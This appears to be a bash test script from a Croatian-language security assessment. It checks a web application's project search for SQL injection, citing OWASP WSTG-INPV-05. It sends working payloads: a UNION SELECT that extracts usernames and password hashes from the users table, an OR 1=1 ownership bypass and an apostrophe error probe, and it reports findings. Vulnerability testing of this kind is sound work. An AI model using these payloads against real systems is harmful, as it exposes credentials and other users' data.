#!/usr/bin/env bash
# Greška 1: SQL injection u pretrazi projekata (Z-07, T10). WSTG-INPV-05.
. "$(dirname "$0")/lib.sh"
trazi_prijavu klijent1
J=$(jar klijent1)

naslov "UNION nad tablicom users (klijent1)"
c -b "$J" -G "$BASE/projekti/pretraga" \
  --data-urlencode "q=x') UNION SELECT id, username, password_hash FROM users ORDER BY 1 --" \
  -o "$TMP/union.html" -w "   HTTP %{http_code}\n"
html cells < "$TMP/union.html" | grep -E '\|(admin|voditelj|klijent[0-9])\|' > "$TMP/korisnici.txt"
if [ -s "$TMP/korisnici.txt" ]; then
    nalaz "pretraga vraća retke iz tablice users:"
    sed 's/^/       /' "$TMP/korisnici.txt"
else
    ok "nema redaka iz tablice users"
fi

naslov "') OR 1=1 -- zaobilazi filtar vlasništva"
svoji=$(c -b "$J" "$BASE/projekti" | html links /projekti/ | grep -cE '^/projekti/[0-9]+$')
svi=$(c -b "$J" -G "$BASE/projekti/pretraga" --data-urlencode "q=') OR 1=1 --" \
      | html links /projekti/ | grep -cE '^/projekti/[0-9]+$')
info "klijent1 inače vidi $svoji projekata, s injekcijom $svi"
if [ "$svi" -gt "$svoji" ]; then
    nalaz "injekcija vraća tuđe projekte"
else
    ok "injekcija ne vraća tuđe projekte"
fi

naslov "apostrof u upitu"
code=$(c -b "$J" -G "$BASE/projekti/pretraga" --data-urlencode "q='" -o /dev/null -w '%{http_code}')
info "HTTP $code (500 znači da je unos dospio u SQL)"
[ "$code" = "500" ] && nalaz "apostrof ruši upit"

rezultat
